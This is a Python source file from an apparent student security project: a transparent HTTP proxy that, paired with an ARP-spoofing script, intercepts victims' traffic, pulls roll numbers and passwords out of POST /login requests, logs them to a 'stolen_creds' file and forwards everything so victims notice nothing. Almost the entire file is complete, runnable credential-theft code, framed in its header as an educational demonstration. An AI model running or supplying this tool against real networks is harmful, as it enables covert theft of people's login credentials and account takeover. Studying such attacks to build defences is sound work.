# =============================================================================
# attacker/proxy.py — Transparent HTTP Credential-Intercepting Proxy
# =============================================================================
#
# FOR EDUCATIONAL / FYP DEMO PURPOSES ONLY.
# Run ONLY on networks where you have explicit written permission.
#
# How it works:
#   1. Listens on port 8080 (same port as the legit server)
#   2. Via ARP poisoning (arp_spoof.py), the victim's traffic already arrives
#      here instead of the legit server
#   3. This proxy forwards ALL requests transparently to the legit server
#   4. EXCEPTION: POST /login → credentials are extracted and logged FIRST,
#      then the request is forwarded normally
#   5. Victim receives identical responses and never notices anything
#
# Setup:
#   - Set LEGIT_SERVER_IP to the IP of the machine running legit-server/server.py
#   - Run this script on the attacker machine (same machine running arp_spoof.py)
#
# Run:
#   python proxy.py
#
# Dependencies: none (uses stdlib only)
# =============================================================================

import socket
import threading
import urllib.parse
from datetime import datetime
from pathlib import Path

# =============================================================================
# CONFIGURATION
# =============================================================================
#
# SINGLE LAPTOP DEMO (current setup):
#   LEGIT_SERVER_IP   = "127.0.0.1"
#   LEGIT_SERVER_PORT = 8081
#   LISTEN_PORT       = 8080
#   Victim connects to: http://<your-wifi-ip>:8080/
#
# UNIVERSITY VIVA — 2 MACHINE DEMO (transparent, victim never sees port change):
#   Machine A (legit server): run legit-server/server.py  → port 8080
#   Machine B (this machine): run proxy.py                → LISTEN_PORT 8080
#                              run arp_spoof.py            → poisons victim
#   LEGIT_SERVER_IP   = "<Machine A WiFi IP>"   e.g. "192.168.1.100"
#   LEGIT_SERVER_PORT = 8080
#   LISTEN_PORT       = 8080
#   Victim connects to: http://<Machine A IP>:8080/   ← same URL, never changes
#   ARP spoofing silently redirects victim to Machine B first
#
# =============================================================================
LEGIT_SERVER_IP   = "127.0.0.1"   # ← change to other laptop's IP for 2-machine demo
LEGIT_SERVER_PORT = 8082           # legit server listens internally on 8082
LISTEN_PORT       = 8080           # must match the port victim connects to (same as legit server's public port)

# ── Paths ─────────────────────────────────────────────────────────────────────
BASE_DIR    = Path(__file__).resolve().parent
LOGS_DIR    = BASE_DIR.parent / "logs"
CREDS_LOG   = LOGS_DIR / "stolen_creds.txt"
ATTACK_FLAG = LOGS_DIR / "attack_active.flag"  # created by arp_spoof.py when active


def is_attack_active() -> bool:
    """Returns True only when arp_spoof.py is running (flag file exists)."""
    return ATTACK_FLAG.exists()

# ── ANSI colour helpers ───────────────────────────────────────────────────────
RED   = "\033[91m"
BOLD  = "\033[1m"
RESET = "\033[0m"


# ── Read a complete HTTP request from a socket ────────────────────────────────
def read_full_request(sock: socket.socket) -> bytes:
    """
    Reads until we have a complete HTTP request including body.
    Handles Content-Length for POST bodies.
    Returns the raw request bytes.
    """
    data = b""
    sock.settimeout(10)

    try:
        # Phase 1: read until end of headers
        while b"\r\n\r\n" not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk

        if b"\r\n\r\n" not in data:
            return data  # incomplete request, return what we have

        header_end = data.index(b"\r\n\r\n") + 4
        header_bytes = data[:header_end]
        body_bytes   = data[header_end:]

        # Phase 2: if there's a Content-Length, read the full body
        content_length = 0
        for line in header_bytes.decode("utf-8", errors="replace").split("\r\n"):
            if line.lower().startswith("content-length:"):
                try:
                    content_length = int(line.split(":", 1)[1].strip())
                except ValueError:
                    pass
                break

        while len(body_bytes) < content_length:
            chunk = sock.recv(4096)
            if not chunk:
                break
            body_bytes += chunk

        return header_bytes + body_bytes

    except socket.timeout:
        return data


# ── Read a complete HTTP response from a socket ───────────────────────────────
def read_full_response(sock: socket.socket) -> bytes:
    """
    Reads the full response from the upstream server until connection closes.
    """
    data = b""
    sock.settimeout(5)
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data


# ── Extract roll / password from a URL-encoded POST body ─────────────────────
def extract_creds(body: str) -> tuple[str, str]:
    params = urllib.parse.parse_qs(body, keep_blank_values=True)
    # Support both field names in case HTML uses 'username' or 'roll_number'
    roll     = params.get("roll_number", params.get("username", ["(unknown)"]))[0]
    password = params.get("password", ["(unknown)"])[0]
    return roll, password


# ── Log stolen credentials to file and print to terminal ─────────────────────
def log_stolen(roll: str, password: str) -> None:
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[STOLEN] Roll: {roll} | Pass: {password} | Time: {timestamp}"

    # Print in red to terminal
    print(f"\n{RED}{BOLD}{line}{RESET}\n", flush=True)

    # Persist to log file
    LOGS_DIR.mkdir(parents=True, exist_ok=True)
    with CREDS_LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")


# ── Handle a single victim connection ────────────────────────────────────────
def handle_client(client_sock: socket.socket, client_addr: tuple) -> None:
    try:
        # Read the full HTTP request from the victim
        raw_request = read_full_request(client_sock)
        if not raw_request:
            return

        # Parse the first line to get method + path
        first_line = raw_request.split(b"\r\n")[0].decode("utf-8", errors="replace")
        parts  = first_line.split(" ")
        method = parts[0] if len(parts) > 0 else ""
        path   = parts[1] if len(parts) > 1 else "/"

        print(f"[>] {client_addr[0]}  {method} {path}", flush=True)

        # ── Intercept credentials on POST /login ──────────────────────────
        if method.upper() == "POST" and path.rstrip("/") == "/login":
            # Split headers and body
            if b"\r\n\r\n" in raw_request:
                _, _, body_bytes = raw_request.partition(b"\r\n\r\n")
                body_str = body_bytes.decode("utf-8", errors="replace")
                roll, password = extract_creds(body_str)
                if is_attack_active():
                    log_stolen(roll, password)
                else:
                    print(f"[>] POST /login — attack inactive, forwarding silently", flush=True)

        # ── Forward request to legit server ───────────────────────────────
        upstream = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        upstream.settimeout(10)
        upstream.connect((LEGIT_SERVER_IP, LEGIT_SERVER_PORT))
        upstream.sendall(raw_request)

        # ── Read response from legit server and relay to victim ───────────
        response = read_full_response(upstream)
        upstream.close()

        client_sock.sendall(response)

    except ConnectionRefusedError:
        print(f"[!] Could not connect to legit server at "
              f"{LEGIT_SERVER_IP}:{LEGIT_SERVER_PORT} — is it running?",
              flush=True)
        # Send a plain error so victim's browser doesn't hang forever
        error_body = b"<h2>Service Unavailable</h2>"
        error_resp = (
            b"HTTP/1.1 503 Service Unavailable\r\n"
            b"Content-Type: text/html\r\n"
            b"Content-Length: " + str(len(error_body)).encode() + b"\r\n"
            b"Connection: close\r\n\r\n" + error_body
        )
        try:
            client_sock.sendall(error_resp)
        except OSError:
            pass

    except Exception as exc:
        print(f"[!] Error handling {client_addr}: {exc}", flush=True)

    finally:
        try:
            client_sock.close()
        except OSError:
            pass


# ── Main ──────────────────────────────────────────────────────────────────────
def main() -> None:
    if not LEGIT_SERVER_IP:
        print("[!] Set LEGIT_SERVER_IP at the top of this script first.")
        return

    LOGS_DIR.mkdir(parents=True, exist_ok=True)

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    try:
        srv.bind(("0.0.0.0", LISTEN_PORT))
    except OSError as e:
        print(f"[!] Could not bind to port {LISTEN_PORT}: {e}")
        print("    Make sure nothing else is running on that port.")
        return

    srv.listen(50)

    print(f"{'='*60}")
    print(f"  Shieldify MITM Proxy")
    print(f"{'='*60}")
    print(f"  Listening on  : 0.0.0.0:{LISTEN_PORT}")
    print(f"  Forwarding to : {LEGIT_SERVER_IP}:{LEGIT_SERVER_PORT}")
    print(f"  Logging creds : {CREDS_LOG}")
    print(f"  Dashboard     : http://127.0.0.1:9000/")
    print(f"{'='*60}")
    print(f"  Waiting for victims...\n")

    try:
        while True:
            client_sock, client_addr = srv.accept()
            t = threading.Thread(
                target=handle_client,
                args=(client_sock, client_addr),
                daemon=True,
            )
            t.start()

    except KeyboardInterrupt:
        print("\n[*] Proxy stopped.")
    finally:
        srv.close()


if __name__ == "__main__":
    main()
